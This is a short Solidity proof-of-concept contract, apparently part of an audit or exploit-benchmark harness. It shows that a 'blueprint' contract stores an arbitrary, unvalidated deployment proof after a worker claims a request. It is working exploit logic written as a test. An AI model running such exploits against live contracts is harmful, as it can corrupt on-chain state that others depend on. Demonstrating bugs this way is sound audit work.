// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_196_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        bytes32 pid = bytes32(uint256(0x1234));
        string memory proposal = "proposal";
        string memory url = "https://example.com";

        // 1. Create a public deployment request (status = Issued)
        bytes32 requestID = blueprint.createProjectIDAndDeploymentRequest(pid, proposal, url);

        // 2. Worker claims the request, moving status to Pickup
        blueprint.submitDeploymentRequest(pid, requestID);

        // 3. Submit an arbitrary, unvalidated proof string
        string memory garbage = "!!!not-base64!!!";
        bytes memory data = abi.encodeWithSignature(
            "submitProofOfDeployment(bytes32,bytes32,string)",
            pid, requestID, garbage
        );
        bool ok = _bypass("arbitraryProofAccepted", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // 4. Assert the forbidden effect: garbage proof is stored
        assertEq(blueprint.getDeploymentProof(requestID), garbage, "proof not stored");
    }
}
